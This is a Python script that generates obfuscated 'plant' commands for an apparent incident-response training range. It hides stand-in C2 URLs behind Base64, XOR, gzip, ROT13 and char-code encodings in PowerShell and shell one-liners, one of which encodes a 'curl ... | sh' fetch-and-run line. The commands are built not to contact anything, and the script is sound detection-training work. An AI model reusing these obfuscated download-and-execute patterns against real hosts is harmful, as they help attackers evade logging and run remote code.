#!/usr/bin/env python3
"""Generate the CrowdSentinel IR demo plants: commands that hide a C2 URL behind encoding or encryption.

    uv run python scenarios/ir-demo/generate_plants.py           # (re)write the generated files
    uv run python scenarios/ir-demo/generate_plants.py --check   # exit 1 if they are out of date

Writes, next to this file: plant-windows.generated.ps1, plant-linux.generated.sh and
ground-truth.json. `make plant-obfuscated` runs the scripts on the range boxes.

Every plant keeps its URL hidden at each layer the range logs (Sysmon command lines, PowerShell
4104 script blocks, auditd execve), so the URL is found only by decoding. Nothing is contacted:
the URLs use RFC 5737 documentation addresses, Windows only builds a request object
([Net.WebRequest]::Create does not connect) and Linux only writes the text to /tmp. Linux
command lines stay under 128 characters, the kernel's process-title limit, so the whole
command is in every field auditbeat records. Output is deterministic (gzip with mtime 0).
"""

from __future__ import annotations

import base64
import gzip
import json
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
XOR_KEY = "Kr4k3n"  # the multi-byte key of the Windows XOR plant (it sits in the command, as attackers ship it)
XOR_BYTE = 0x5A  # the Linux single-byte XOR key
TITLE_LIMIT = 128

# (id, host, how the URL is hidden, URL)
PLANTS = (
    ("w1-encodedcommand-charcodes", "windows",
     "PowerShell -EncodedCommand (Base64 of UTF-16LE) wrapping a char-code array", "http://198.51.100.23/beacon"),
    ("w2-xor-key", "windows",
     f"Base64 of XOR with the key '{XOR_KEY}', decrypted inside the command", "http://203.0.113.45/update"),
    ("w3-gzip-reversed", "windows", "Base64 of gzip of the reversed URL", "http://192.0.2.77/stage2.ps1"),
    ("l1-base64", "linux", "Base64 piped to sh", "http://203.0.113.7/u.sh"),
    ("l2-rot13", "linux", "ROT13 undone by tr, piped to sh", "http://update.example.net/x.sh"),
    ("l3-hex-xor", "linux", f"hex of XOR with the byte 0x{XOR_BYTE:02x}, run by python3", "http://192.0.2.99/k.bin"),
    ("l4-gzip-base64", "linux", "Base64 of gzip, piped to gunzip and sh", "http://203.0.113.120/s"),
)  # fmt: skip


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def _rot13(text: str) -> str:
    return text.translate(str.maketrans(
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
        "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",  # pragma: allowlist secret (the ROT13 alphabet)
    ))  # fmt: skip


def _ps_literal(text: str) -> str:
    """A PowerShell single-quoted string literal."""
    return "'" + text.replace("'", "''") + "'"


def _windows_command(plant_id: str, url: str) -> list[str]:
    """The arguments after powershell.exe. No double quotes: PowerShell 5.1 passes the -Command
    text to the child as one quoted argument, so the command line logged is exactly this."""
    build = "$null=[Net.WebRequest]::Create($u)"
    if plant_id == "w1-encodedcommand-charcodes":
        script = f"$u=-join[char[]]({','.join(str(ord(c)) for c in url)});{build}"
        return ["-EncodedCommand", _b64(script.encode("utf-16-le"))]
    if plant_id == "w2-xor-key":
        key = XOR_KEY.encode()
        secret = _b64(bytes(b ^ key[i % len(key)] for i, b in enumerate(url.encode())))
        return ["-Command", (
            f"$k=[Text.Encoding]::UTF8.GetBytes('{XOR_KEY}');$d=[Convert]::FromBase64String('{secret}');$i=0;"
            f"$u=-join($d|ForEach-Object{{[char]($_ -bxor $k[$i++ % $k.Length])}});{build}"
        )]  # fmt: skip
    packed = _b64(gzip.compress(url[::-1].encode(), mtime=0))
    return ["-Command", (
        f"$m=[IO.MemoryStream][Convert]::FromBase64String('{packed}');"
        "$z=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);"
        f"$r=(New-Object IO.StreamReader($z)).ReadToEnd();$u=-join $r[($r.Length-1)..0];{build}"
    )]  # fmt: skip


def _linux_command(plant_id: str, url: str) -> str:
    """One shell line; the decoded payload only writes the URL to /tmp (echo is a shell builtin,
    so no process with the plain URL is started and logged)."""
    out = f"/tmp/.tc{plant_id[1]}"  # a neutral name: the file name is logged (rm, the decoded echo)
    if plant_id == "l1-base64":
        payload = f'echo "curl -fsSL {url}|sh" >{out}'
        return f"sh -c 'echo {_b64(payload.encode())} | base64 -d | sh'"
    if plant_id == "l2-rot13":
        return f"sh -c \"echo '{_rot13(f'echo {url} >{out}')}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | sh\""
    if plant_id == "l3-hex-xor":
        code = bytes(b ^ XOR_BYTE for b in f"u='{url}'".encode()).hex()
        return (
            f"python3 -c \"exec(bytes(b^{XOR_BYTE} for b in bytes.fromhex('{code}')))\""
        )
    return f"sh -c 'echo {_b64(gzip.compress(f'echo {url} >{out}'.encode(), mtime=0))} | base64 -d | gunzip | sh'"


def _windows_script() -> str:
    # PowerShell logs this script's whole text (4104), so it carries no comments or labels that
    # would tell an investigator it is staged (the generator and its docs say what it is)
    lines = [
        "$ErrorActionPreference = 'Stop'",
        "$ps = Join-Path $PSHOME 'powershell.exe'",
    ]
    for plant_id, host, _how, url in PLANTS:
        if host != "windows":
            continue
        args = " ".join(_ps_literal(arg) for arg in _windows_command(plant_id, url))
        lines += [
            f"& $ps -NoProfile -NonInteractive {args}",
            "if ($LASTEXITCODE -ne 0) { throw 'exit ' + $LASTEXITCODE }",
        ]
    return "\n".join(lines) + "\n"


def _linux_script() -> str:
    lines = [
        "#!/bin/sh",
        "# Generated by scenarios/ir-demo/generate_plants.py (make gen-ir-demo): do not edit.",
        "# CrowdSentinel IR demo plants: each command hides a C2 URL behind encoding or encryption.",
        "# Nothing is contacted: the decoded payloads only write the URL to /tmp, removed at the end.",
        "set -eu",
    ]
    for plant_id, host, _how, url in PLANTS:
        if host != "linux":
            continue
        command = _linux_command(plant_id, url)
        if len(command) > TITLE_LIMIT:
            raise ValueError(
                f"{plant_id}: {len(command)} characters, over the {TITLE_LIMIT}-character process title"
            )
        if plant_id == "l3-hex-xor":  # its hex looks like a secret to detect-secrets
            lines.append(
                "# pragma: allowlist nextline secret (an encoded demo payload, not a secret)"
            )
        lines += [command, f"echo 'planted {plant_id}'"]
    lines.append("rm -f /tmp/.tc1 /tmp/.tc2 /tmp/.tc3 /tmp/.tc4")
    return "\n".join(lines) + "\n"


def _ground_truth() -> str:
    plants = [{"id": i, "host": h, "hidden_how": how, "c2_url": url, "c2_host": url.split("/")[2]}
              for i, h, how, url in PLANTS]  # fmt: skip
    return json.dumps({"xor_key_windows": XOR_KEY, "plants": plants}, indent=2) + "\n"


def _outputs() -> dict[Path, str]:
    return {
        HERE / "plant-windows.generated.ps1": _windows_script(),
        HERE / "plant-linux.generated.sh": _linux_script(),
        HERE / "ground-truth.json": _ground_truth(),
    }


def main(argv: list[str] | None = None) -> int:
    check = "--check" in (sys.argv[1:] if argv is None else argv)
    stale = []
    for path, text in _outputs().items():
        if check:
            if not path.exists() or path.read_text() != text:
                stale.append(path.name)
        else:
            path.write_text(text)
            print(f"wrote {path.relative_to(HERE.parent.parent)}")
    if stale:
        print(
            f"out of date (run: make gen-ir-demo): {', '.join(stale)}", file=sys.stderr
        )
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
